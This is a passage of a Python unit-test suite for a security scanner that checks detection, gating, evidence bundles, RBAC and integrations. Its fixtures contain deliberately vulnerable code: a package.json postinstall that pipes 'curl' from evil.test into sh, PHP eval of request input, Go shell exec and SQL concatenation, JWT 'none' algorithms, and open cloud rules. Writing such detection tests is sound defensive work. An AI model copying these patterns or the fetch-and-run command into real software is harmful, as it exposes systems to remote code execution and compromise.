            # 4. High-entropy secret in JS (constructed dynamically in test to avoid static self-scan)
            high_ent = "aB9xK2mP7qR4vT8wY1zN5cF3hJ6dL0sG"
            (root / "client.js").write_text(f"const my_custom_token = '{high_ent}';\n", encoding="utf-8")

            res = coordinator_scan(
                ScanRequest(project_path=str(root), offline=True, skip_git=True, use_cache=False)
            )
            checks = {f.check for f in res.findings}
            self.assertIn("k8s-privileged-container", checks)
            self.assertIn("k8s-host-network", checks)
            self.assertIn("k8s-run-as-root", checks)
            self.assertIn("tf-publicly-accessible-db", checks)
            self.assertIn("tf-encryption-disabled", checks)
            self.assertIn("gha-permissions-write-all", checks)
            self.assertIn("gha-script-injection", checks)
            self.assertIn("high-entropy-secret", checks)

            # 5. Auto-Fix --backup creates .amamn.bak safely
            (root / ".env.production").write_text("APP_DEBUG=true\n", encoding="utf-8")
            props = generate_autofix_proposals(str(root), [])
            applied = apply_proposals(props, project_path=str(root), backup=True)
            self.assertEqual(applied, 1)
            self.assertTrue((root / ".env.production.amamn.bak").exists())
            self.assertIn("APP_DEBUG=false", (root / ".env.production").read_text(encoding="utf-8"))

    def test_shared_context_adapters_preserve_results_and_reuse_text(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "resources" / "views").mkdir(parents=True)
            (root / ".amamn.yml").write_text(
                "rules:\n"
                "  - id: forbid-debug\n"
                "    extensions: [.php]\n"
                "    pattern: \\bdebug_marker\\b\n",
                encoding="utf-8",
            )
            (root / "Service.php").write_text(
                "<?php class Service {\n"
                "  public function findUnsafe($term) { return DB::raw('x' . $term); }\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "Controller.php").write_text(
                "<?php class Controller {\n"
                "  public function search($request, $svc) {\n"
                "    $q = $request->input('q');\n"
                "    DB::raw('x' . $q);\n"
                "    return $svc->findUnsafe($q);\n"
                "  }\n"
                "}\n",
                encoding="utf-8",
            )
            (root / "custom.php").write_text("<?php debug_marker();\n", encoding="utf-8")
            (root / "resources" / "views" / "form.blade.php").write_text(
                '<script src="https://cdn.example.com/lib.js"></script>\n'
                '<form method="POST" action="/save"><input name="x"></form>\n',
                encoding="utf-8",
            )

            def fingerprints(findings):
                return sorted((f.check, f.severity, f.location, f.line) for f in findings)

            # Public path APIs retain their behavior for third-party integrations.
            expected_php = fingerprints(scan_php_taint_directory(str(root)))
            expected_cross = fingerprints(scan_cross_file_php_taint(str(root)))
            expected_frontend = fingerprints(audit_frontend_templates(str(root)))
            expected_custom = fingerprints(scan_with_custom_rules(str(root)))

            # Coordinator adapters share one snapshot and return identical findings.
            ctx = ScanContext(str(root))
            self.assertEqual(expected_php, fingerprints(scan_php_taint_context(ctx)))
            self.assertEqual(expected_cross, fingerprints(scan_cross_file_php_taint_context(ctx)))
            self.assertEqual(expected_frontend, fingerprints(audit_frontend_templates_context(ctx)))
            self.assertEqual(expected_custom, fingerprints(scan_with_custom_rules_context(ctx)))

            metrics = ctx.cache_metrics()
            # Only the 4 PHP/Blade files are read; .amamn.yml is skipped by custom-rule extension pre-filtering
            self.assertEqual(metrics["workspace_text_reads"], 4)
            self.assertGreater(metrics["workspace_text_cache_hits"], 0)

            res = coordinator_scan(
                ScanRequest(project_path=str(root), offline=True, skip_git=True, jobs=4, use_cache=False)
            )
            self.assertGreater(res.metrics["workspace_text_cache_hits"], 0)
            self.assertLessEqual(res.metrics["workspace_text_reads"], res.metrics["files_indexed"])

    def test_custom_rules_prefilter_offline_strict_and_partial_outputs(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / ".amamn.yml").write_text(
                "rules:\n"
                "  - id: forbid-marker\n"
                "    extensions: [.php]\n"
                "    pattern: \\bforbid_me\\b\n",
                encoding="utf-8",
            )
            (root / "app.php").write_text("<?php forbid_me();\n", encoding="utf-8")
            (root / "notes.txt").write_text("forbid_me() in plain text\n", encoding="utf-8")

            # 1. Extension pre-filtering avoids reading unrelated files into ScanContext cache
            ctx = ScanContext(str(root))
            custom_hits = scan_with_custom_rules_context(ctx)
            self.assertEqual(len(custom_hits), 1)
            self.assertEqual(ctx.cache_metrics()["workspace_text_reads"], 1)

            # 2. --offline fails --strict release gate and records transparent telemetry
            strict_offline = coordinator_scan(
                ScanRequest(project_path=str(root), offline=True, skip_git=True, strict=True, use_cache=False)
            )
            self.assertTrue(strict_offline.strict_failed)
            telem_by_name = {t.name: t for t in strict_offline.telemetry}
            self.assertEqual(telem_by_name["sca"].coverage, "offline")
            self.assertEqual(telem_by_name["git"].status, "skipped")

            # 3. PR comment and SARIF both surface partial coverage metadata
            summary = build_summary(
                None,
                str(root),
                custom_hits,
                scan_scope="delta",
                is_partial=True,
                base_ref="origin/main",
            )
            pr_md = render_pr_comment(summary)
            self.assertIn("PARTIAL COVERAGE", pr_md)
            self.assertIn("origin/main", pr_md)

            sarif_path = root / "report.sarif"
            export_sarif(custom_hits, str(sarif_path), scan_scope="delta", is_partial=True, base_ref="origin/main")
            sarif_doc = json.loads(sarif_path.read_text(encoding="utf-8"))
            props = sarif_doc["runs"][0]["properties"]
            self.assertTrue(props["isPartial"])
            self.assertEqual(props["scanScope"], "delta")
            self.assertEqual(props["baseRef"], "origin/main")

    def test_v32_cloud_supply_api_mobile_go_gitignore_explain_diff_and_ci(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            # 1. .gitignore support (ignores generated/ but keeps .env.production scannable)
            (root / ".gitignore").write_text("generated/\n*.log\n.env.production\n", encoding="utf-8")
            (root / "generated").mkdir()
            (root / "generated" / "skip.php").write_text("<?php eval($_GET['x']);\n", encoding="utf-8")
            (root / ".env.production").write_text("APP_DEBUG=true\n", encoding="utf-8")
            ctx = ScanContext(str(root))
            rels = {e.rel_path.replace("\\", "/") for e in ctx.files}
            self.assertNotIn("generated/skip.php", rels)
            self.assertIn(".env.production", rels)

            # 2. Cloud, Nginx & Supply Chain fixtures
            (root / "firestore.rules").write_text(
                "service cloud.firestore {\n  match /databases/{d}/documents { allow read, write: if true; }\n}\n",
                encoding="utf-8",
            )
            (root / "supabase").mkdir()
            (root / "supabase" / "001.sql").write_text(
                "CREATE TABLE public.orders (id int);\n"
                "CREATE POLICY open_upd ON public.orders FOR UPDATE USING (true);\n",
                encoding="utf-8",
            )
            (root / "nginx.conf").write_text(
                "http {\n  server_tokens on;\n  autoindex on;\n  ssl_protocols TLSv1.1 TLSv1.2;\n}\n",
                encoding="utf-8",
            )
            (root / ".github" / "workflows").mkdir(parents=True)
            (root / ".github" / "workflows" / "pr.yml").write_text(
                "on: pull_request_target\njobs:\n  t:\n    steps:\n"
                "      - uses: actions/checkout@v4\n"
                "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n",
                encoding="utf-8",
            )
            (root / "package.json").write_text(
                json.dumps({"name": "demo", "scripts": {"postinstall": "curl -s https://evil.test/x.sh | sh"}}),
                encoding="utf-8",
            )
            (root / "package-lock.json").write_text(
                json.dumps({"packages": {"node_modules/gplpkg": {"version": "1.0.0", "license": "AGPL-3.0-only"}}}),
                encoding="utf-8",
            )

            # 3. GraphQL, JWT, Go (+ go.mod), React/Vue/Angular & AndroidManifest
            (root / "server.js").write_text(
                "const { ApolloServer } = require('apollo-server');\n"
                "const jwt = require('jsonwebtoken');\n"
                "new ApolloServer({ introspection: true, playground: true });\n"
                "jwt.verify(tok, sec, { algorithms: ['HS256', 'none'] });\n",
                encoding="utf-8",
            )
            (root / "auth.py").write_text(
                "import jwt\njwt.decode(tok, options={'verify_signature': False})\n",
                encoding="utf-8",
            )
            (root / "go.mod").write_text(
                "module example.com/app\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.9.1\n)\n",
                encoding="utf-8",
            )
            (root / "main.go").write_text(
                'package main\nimport ("crypto/tls"; "math/rand"; "os/exec")\n'
                'func f(db any, u string) {\n'
                '  token := rand.Int()\n'
                '  _ = &tls.Config{InsecureSkipVerify: true}\n'
                '  db.Query("SELECT * FROM users WHERE id=" + u)\n'
                '  exec.Command("sh", "-c", u)\n'
                '  _ = token\n}\n',
                encoding="utf-8",
            )
            (root / "App.tsx").write_text(
                "export const X = ({h}: any) => <div dangerouslySetInnerHTML={{__html: h}} />;\n",
                encoding="utf-8",
            )
            (root / "Card.vue").write_text('<template><div v-html="rawHtml"></div></template>\n', encoding="utf-8")
            (root / "safe.ts").write_text("this.sanitizer.bypassSecurityTrustHtml(userInput);\n", encoding="utf-8")
            (root / "AndroidManifest.xml").write_text(
                '<application android:debuggable="true" android:usesCleartextTraffic="true" android:allowBackup="true"/>\n',
                encoding="utf-8",
            )

            res = coordinator_scan(ScanRequest(project_path=str(root), offline=True, skip_git=True, use_cache=False))
            checks = {f.check for f in res.findings}
            for expected in (
                "firebase-open-write-rules",
                "postgres-table-missing-rls",
                "postgres-rls-policy-using-true",
                "nginx-autoindex-on",
                "nginx-weak-tls-protocol",
                "nginx-server-tokens-on",
                "gha-unpinned-action",
                "gha-pull-request-target-checkout",
                "npm-suspicious-lifecycle-script",
                "copyleft-license-detected",
                "graphql-introspection-enabled",
                "graphql-playground-enabled",
                "jwt-alg-none",
                "jwt-verify-disabled",
                "go-tls-insecure-skip-verify",
                "go-sql-concat",
                "go-exec-command-shell",
                "go-weak-math-rand",
                "react-dangerously-set-inner-html",
                "vue-v-html-xss",
                "angular-bypass-security-trust",
                "android-debuggable-true",
                "android-cleartext-traffic",
                "android-allow-backup",
            ):
                self.assertIn(expected, checks, f"Missing expected check: {expected}")

            # 4. go.mod collected by SCA
            from seven_tech_amamn.scanners.sca_scanner import collect_dependencies
            deps = collect_dependencies(str(root))
            self.assertIn(("Go", "github.com/gin-gonic/gin", "1.9.1", "go.mod"), deps)

            # 5. explain & diff & multi-CI init
            exp_en = explain_check("jwt-alg-none", lang="en")
            self.assertIsNotNone(exp_en)
            self.assertEqual(exp_en["cwe"], "CWE-347")

            old_p = root / "old.json"
            new_p = root / "new.json"
            old_p.write_text(
                json.dumps({"security_score": 80, "findings": [{"module": "api", "check": "a", "location": "x", "severity": "High"}]}),
                encoding="utf-8",
            )
            new_p.write_text(
                json.dumps({"security_score": 90, "findings": [{"module": "api", "check": "b", "location": "y", "severity": "Low"}]}),
                encoding="utf-8",
            )
            diff = diff_scan_reports(str(old_p), str(new_p))
            self.assertEqual(diff["score_delta"], 10)
            self.assertEqual(diff["introduced_count"], 1)
            self.assertEqual(diff["fixed_count"], 1)

            gl_dir = root / "gl_proj"
            bb_dir = root / "bb_proj"
            gl_dir.mkdir()
            bb_dir.mkdir()
            init_project(str(gl_dir), with_ci=True, ci_provider="gitlab")
            init_project(str(bb_dir), with_ci=True, ci_provider="bitbucket")
            self.assertTrue((gl_dir / ".gitlab-ci.yml").exists())
            self.assertTrue((bb_dir / "bitbucket-pipelines.yml").exists())

            # 6. Web UI session TTL pruning
            web_ui.AUTHENTICATED_SESSIONS["expired-sid"] = 0.0
            web_ui._prune_expired_sessions(now=web_ui.SESSION_TTL_SECONDS + 10.0)
            self.assertNotIn("expired-sid", web_ui.AUTHENTICATED_SESSIONS)

    def test_phase1_rich_finding_registry_policy_presets_evidence_bundle_and_audit_log(self) -> None:
        from seven_tech_amamn.evidence_bundle import (
            create_release_evidence_bundle,
            verify_release_evidence_bundle,
        )
        from seven_tech_amamn.registry import DEFAULT_REGISTRY

        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            (root / "app.php").write_text("<?php eval($_GET['x']);\n", encoding="utf-8")
            policy_file = root / "amamn-policy.yml"
            policy_file.write_text("name: strict-demo\nmax_critical: 0\nmin_score: 95\n", encoding="utf-8")

            # 1. Policy-as-Code Gate + Rich Finding fingerprint + Coverage Matrix + Progress callback
            seen_progress = []
            res = coordinator_scan(
                ScanRequest(
                    project_path=str(root),
                    offline=True,
                    skip_git=True,
                    policy_path=str(policy_file),
                    use_cache=False,
                    progress_callback=lambda name, i, n: seen_progress.append((name, i, n)),
                )
            )
            self.assertEqual(res.gate_decision["decision"], "FAIL")
            self.assertTrue(res.strict_failed)
            self.assertTrue(len(res.coverage_matrix) >= 10)
            self.assertTrue(all(len(f.fingerprint) == 16 for f in res.findings))
            self.assertGreater(len(seen_progress), 0)
            self.assertGreaterEqual(len(DEFAULT_REGISTRY.list_specs()), 15)

            # 2. Cancellation marks scan partial
            cancel = threading.Event()
            cancel.set()
            cancelled = coordinator_scan(
                ScanRequest(project_path=str(root), offline=True, skip_git=True, cancel_event=cancel, use_cache=False)
            )
            self.assertTrue(cancelled.is_partial)

            # 3. Release approval + Audit Log + Release Evidence Bundle (verify & tamper detection)
            db_path = str(root / "audit.db")
            store = HistoryStore(db_path=db_path)
            approval = store.save_release_approval("demo", "v1.0.0", "Diaa", "APPROVED", "LGTM")
            self.assertEqual(store.get_release_approval("demo", "v1.0.0")["approved_by"], "Diaa")
            logs = store.list_audit_log()
            self.assertTrue(any(l["action"] == "release_approval" for l in logs))

            summary = build_summary(None, str(root), res.findings)
            bundle_path = str(root / "evidence.json")
            create_release_evidence_bundle(
                summary=summary,
                gate_decision=res.gate_decision,
                coverage_matrix=res.coverage_matrix,
                output_path=bundle_path,
                release_version="v1.0.0",
                release_approval=approval,
            )
            ver_ok = verify_release_evidence_bundle(bundle_path)
            self.assertTrue(ver_ok["valid"])

            # Tamper with bundle and confirm verification fails
            tampered = json.loads(Path(bundle_path).read_text(encoding="utf-8"))
            tampered["sections"]["gate_decision"]["decision"] = "PASS"
            Path(bundle_path).write_text(json.dumps(tampered), encoding="utf-8")
            ver_bad = verify_release_evidence_bundle(bundle_path)
            self.assertFalse(ver_bad["valid"])
            self.assertIn("gate_decision", ver_bad["mismatched_sections"])

    def test_phase2_vex_sbom_hashes_artifact_attest_drift_triage_and_rule_packs(self) -> None:
        from seven_tech_amamn.artifact_verifier import (
            create_artifact_attestation,
            verify_artifact_attestation,
        )
        from seven_tech_amamn.rule_packs import (
            export_rule_pack,
            install_rule_pack,
            verify_rule_pack,
        )
        from seven_tech_amamn.sbom import generate_cyclonedx_sbom
        from seven_tech_amamn.vex import apply_vex

        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            # 1. OpenVEX filtering
            vex_file = root / "app.vex.json"
            vex_file.write_text(
                json.dumps(
                    {
                        "statements": [
                            {
                                "vulnerability": {"name": "CVE-2024-9999"},
                                "status": "not_affected",
                                "justification": "vulnerable_code_not_in_execute_path",
                            }
                        ]
                    }
                ),
                encoding="utf-8",
            )
            sca_f = Finding(
                module="sca",
                check="vulnerable-dependency:demo",
                severity="High",
                cwe="CWE-1104",
                owasp="A06",
                message="CVE-2024-9999 in demo",
                recommendation="upgrade",
                location="requirements.txt",
            )
            rem, applied = apply_vex([sca_f], str(vex_file))
            self.assertEqual(len(rem), 0)
            self.assertEqual(len(applied), 1)

            # 2. SBOM SHA-256 hashes
            (root / "requirements.txt").write_text("requests==2.32.0\n", encoding="utf-8")
            sbom_doc = generate_cyclonedx_sbom(str(root))
            self.assertTrue(sbom_doc["components"][0]["hashes"][0]["alg"] == "SHA-256")

            # 3. Artifact Integrity Verifier (create, verify, tamper detection)
            art = root / "release.tar.gz"
            art.write_bytes(b"clean-build-artifact-bytes")
            att_path = str(root / "attestation.json")
            create_artifact_attestation([str(art)], att_path, release_version="v2.0.0", signing_key="secret-k")
            self.assertTrue(verify_artifact_attestation(att_path, signing_key="secret-k")["valid"])
            art.write_bytes(b"tampered-artifact-bytes")
            self.assertFalse(verify_artifact_attestation(att_path, signing_key="secret-k")["valid"])

            # 4. Triage & SLA breach detection
            store = HistoryStore(db_path=str(root / "triage.db"))
            store.upsert_triage("abc123def4567890", "demo", owner="alice", status="open", sla_due="2020-01-01")
            rows = store.list_triage("demo")
            self.assertEqual(len(rows), 1)
            self.assertTrue(rows[0]["sla_breached"])

            # 5. Rule Pack Manager (export, verify, install, ReDoS guard)
            pack_path = str(root / "pack.json")
            export_rule_pack(
                name="laravel-extra",
                version="1.0.0",
                rules=[{"id": "no-dd", "severity": "Low", "extensions": [".php"], "pattern": r"\bdd\s*\("}],
                output_path=pack_path,
                signing_key="pack-key",
            )
            self.assertTrue(verify_rule_pack(pack_path, signing_key="pack-key")["valid"])
            inst = install_rule_pack(pack_path, str(root), signing_key="pack-key")
            self.assertEqual(inst["total_rules"], 1)
            self.assertTrue((root / ".amamn.json").exists())

            # 6. Monitor Drift & Alert Deduplication (local mock HTTP server)
            class _Handler(web_ui.BaseHTTPRequestHandler):
                def log_message(self, fmt, *a):
                    return
                def do_GET(self):
                    self.send_response(200)
                    self.send_header("Content-Type", "text/plain")
                    self.end_headers()
                    self.wfile.write(b"ok")

            srv = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                from seven_tech_amamn.monitor import run_passive_monitor
                url = f"http://127.0.0.1:{port}/"
                db_m = str(root / "mon.db")
                m1 = run_passive_monitor([url], {"127.0.0.1"}, db_path=db_m, release_version="v1.0", detect_drift=True)
                self.assertTrue(m1["should_alert"])
                # Second identical run should NOT re-alert (deduplicated!)
                m2 = run_passive_monitor([url], {"127.0.0.1"}, db_path=db_m, release_version="v1.0", detect_drift=True)
                self.assertFalse(m2["should_alert"])
                self.assertFalse(m2["drift"][0]["drift_detected"])
            finally:
                srv.shutdown()
                srv.server_close()

    def test_phase3_integrations_rbac_web_ui_governance_and_jetbrains(self) -> None:
        from seven_tech_amamn.integrations import (
            build_slack_blocks,
            create_jira_issue,
            create_linear_issue,
        )
        from seven_tech_amamn.rbac import has_permission, require_permission

        # 1. Jira, Linear & Slack Block Kit (dry-run, metadata-only, HTTPS enforced)
        f = Finding(
            module="sast",
            check="php-eval",
            severity="Critical",
            cwe="CWE-95",
            owasp="A03",
            message="Dangerous eval",
            recommendation="Remove eval",
            location="index.php",
            line=10,
        )
        jira_res = create_jira_issue("https://jira.example.com", "sec@ex.com", "tok", f, "SEC", dry_run=True)
        self.assertTrue(jira_res["dry_run"])
        self.assertIn(f"fp-{f.fingerprint}", jira_res["payload"]["fields"]["labels"])
        with self.assertRaises(ValueError):
            create_jira_issue("http://insecure.local", "a", "b", f, "SEC", dry_run=True)

        lin_res = create_linear_issue("lin-key", "team-1", f, dry_run=True)
        self.assertTrue(lin_res["dry_run"])
        self.assertEqual(lin_res["payload"]["variables"]["input"]["priority"], 1)

        slack = build_slack_blocks(build_summary(None, None, [f], is_partial=True), project_name="Demo")
        self.assertIn("[PARTIAL]", slack["text"])

        # 2. RBAC permissions
        self.assertFalse(has_permission("viewer", "release:approve"))
        self.assertTrue(has_permission("release_manager", "release:approve"))
        with self.assertRaises(PermissionError):
            require_permission("developer", "release:approve")

        # 3. Web UI governance APIs (/api/scanners, /api/triage, /api/release/approve, /api/audit-log) + RBAC
        with tempfile.TemporaryDirectory() as tmpdir:
            prev_key = web_ui.REQUIRED_API_KEY
            prev_store = web_ui.HISTORY_STORE
            web_ui.REQUIRED_API_KEY = "phase3-key"
            web_ui.HISTORY_STORE = HistoryStore(db_path=str(Path(tmpdir) / "ui.db"))
            srv = ThreadingHTTPServer(("127.0.0.1", 0), web_ui.AuditorRequestHandler)
            port = srv.server_address[1]
            web_ui.BOUND_PORT = port
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
                # Viewer denied release approval (403)
                req_deny = urllib.request.Request(
                    f"http://127.0.0.1:{port}/api/release/approve",
                    data=json.dumps({"project_label": "demo", "release_version": "v4.0.0"}).encode("utf-8"),
                    headers={"X-API-Key": "phase3-key", "X-Role": "viewer", "Content-Type": "application/json"},
                    method="POST",
                )
                with self.assertRaises(urllib.error.HTTPError) as ctx_err:
                    opener.open(req_deny, timeout=5)
                try:
                    self.assertEqual(ctx_err.exception.code, 403)
                finally:
                    ctx_err.exception.close()

                # Release manager succeeds (200)
                req_ok = urllib.request.Request(
                    f"http://127.0.0.1:{port}/api/release/approve",
                    data=json.dumps({"project_label": "demo", "release_version": "v4.0.0", "approved_by": "Lead"}).encode("utf-8"),
                    headers={"X-API-Key": "phase3-key", "X-Role": "release_manager", "Content-Type": "application/json"},
                    method="POST",
                )
                with opener.open(req_ok, timeout=5) as resp:
                    self.assertEqual(resp.status, 200)
                    body = json.loads(resp.read().decode("utf-8"))
                    self.assertEqual(body["decision"], "APPROVED")

                # Audit log records the approval
                req_log = urllib.request.Request(
                    f"http://127.0.0.1:{port}/api/audit-log",
                    headers={"X-API-Key": "phase3-key"},
                )
                with opener.open(req_log, timeout=5) as resp:
                    logs = json.loads(resp.read().decode("utf-8"))["items"]
                    self.assertTrue(any(item["action"] == "release_approval" for item in logs))
            finally:
                srv.shutdown()
                srv.server_close()
                web_ui.REQUIRED_API_KEY = prev_key
                web_ui.HISTORY_STORE = prev_store

        # 4. JetBrains plugin scaffold exists
        jb_root = Path(__file__).resolve().parent.parent / "jetbrains-plugin"
        self.assertTrue((jb_root / "src" / "main" / "resources" / "META-INF" / "plugin.xml").exists())
        self.assertTrue((jb_root / "src" / "main" / "kotlin" / "com" / "seventech" / "amamn" / "ScanProjectAction.kt").exists())

    def test_v41_p0_policy_approvals_provenance_py_taint_benchmark_retention_and_stride(self) -> None:
        from seven_tech_amamn.evidence_bundle import (
            create_release_evidence_bundle,
            verify_release_evidence_bundle,
        )
        from seven_tech_amamn.policy import evaluate_release_gate
        from seven_tech_amamn.threat_model import generate_threat_model

        with tempfile.TemporaryDirectory() as tmpdir:
            root = Path(tmpdir)
            # 1. Policy-as-Code required_scanners + require_release_approval
            gate_no_approval = evaluate_release_gate(
                findings=[],
                security_score=100,
                policy={"name": "prod", "required_scanners": ["sast"], "require_release_approval": True},
                telemetry=[],
                is_partial=False,
                release_approval=None,
            )
            self.assertEqual(gate_no_approval["decision"], "FAIL")
            self.assertEqual(len(gate_no_approval["reasons"]), 2)

            # 2. Release Evidence Bundle commit-to-artifact provenance cross-check
            summary = build_summary(None, str(root), [])
            bundle_ok = str(root / "bundle_ok.json")
            create_release_evidence_bundle(
                summary=summary,
                gate_decision={"decision": "PASS"},
                coverage_matrix=[],
                output_path=bundle_ok,
                release_version="v4.1.0",
                git_commit="aaaa1111",
                git_tag="v4.1.0",
                artifact_attestation={"attestation": {"predicate": {"gitCommit": "aaaa1111"}}},
            )
            v_ok = verify_release_evidence_bundle(bundle_ok)
            self.assertTrue(v_ok["valid"])
            self.assertTrue(v_ok["provenance_commit_match"])

            bundle_mismatch = str(root / "bundle_bad.json")
            create_release_evidence_bundle(
                summary=summary,
                gate_decision={"decision": "PASS"},
                coverage_matrix=[],
                output_path=bundle_mismatch,
                release_version="v4.1.0",
                git_commit="aaaa1111",
                artifact_attestation={"attestation": {"predicate": {"gitCommit": "bbbb2222"}}},
            )
            v_bad = verify_release_evidence_bundle(bundle_mismatch)
            self.assertFalse(v_bad["valid"])
            self.assertFalse(v_bad["provenance_commit_match"])

            # 3. Python AST Data-Flow Taint + related_locations + STRIDE Threat Model
            (root / "views.py").write_text(
                "def handler(request, cursor):\n"
                "    uid = request.args.get('id')\n"
                "    q = f'SELECT * FROM users WHERE id = {uid}'\n"
                "    cursor.execute(q)\n",
                encoding="utf-8",
            )
            res = coordinator_scan(ScanRequest(project_path=str(root), offline=True, skip_git=True, use_cache=False))
            taint_hits = [f for f in res.findings if f.check == "py-ast-taint-sqli"]
            self.assertEqual(len(taint_hits), 1)
            self.assertEqual(len(taint_hits[0].related_locations), 2)

            tm = generate_threat_model(str(root), res.findings)
            self.assertGreaterEqual(tm["stride_summary"]["Tampering"], 1)

            # 4. Benchmark per-language & per-rule breakdown
            bench = run_benchmark()
            self.assertGreaterEqual(bench["total_cases"], 35)
            self.assertEqual(bench["f1_score"], 1.0)
            self.assertIn("python", bench["by_language"])
            self.assertIn("go", bench["by_language"])
            self.assertIn("taint-sqli", bench["by_rule"])

            # 5. SQLite 0600 permissions + retention pruning
            db_path = root / "ret.db"
            store = HistoryStore(db_path=str(db_path))
            self.assertEqual(oct(db_path.stat().st_mode & 0o777), "0o600")
            store.record_scan({"generated_at": "2020-01-01T00:00:00+00:00", "project_path": "old", "security_score": 90, "findings_count": 0, "by_severity": {}, "by_module": {}})
            pruned = store.prune_old_records(retention_days=30)
            self.assertEqual(pruned["scans_deleted"], 1)


if __name__ == "__main__":
    unittest.main()
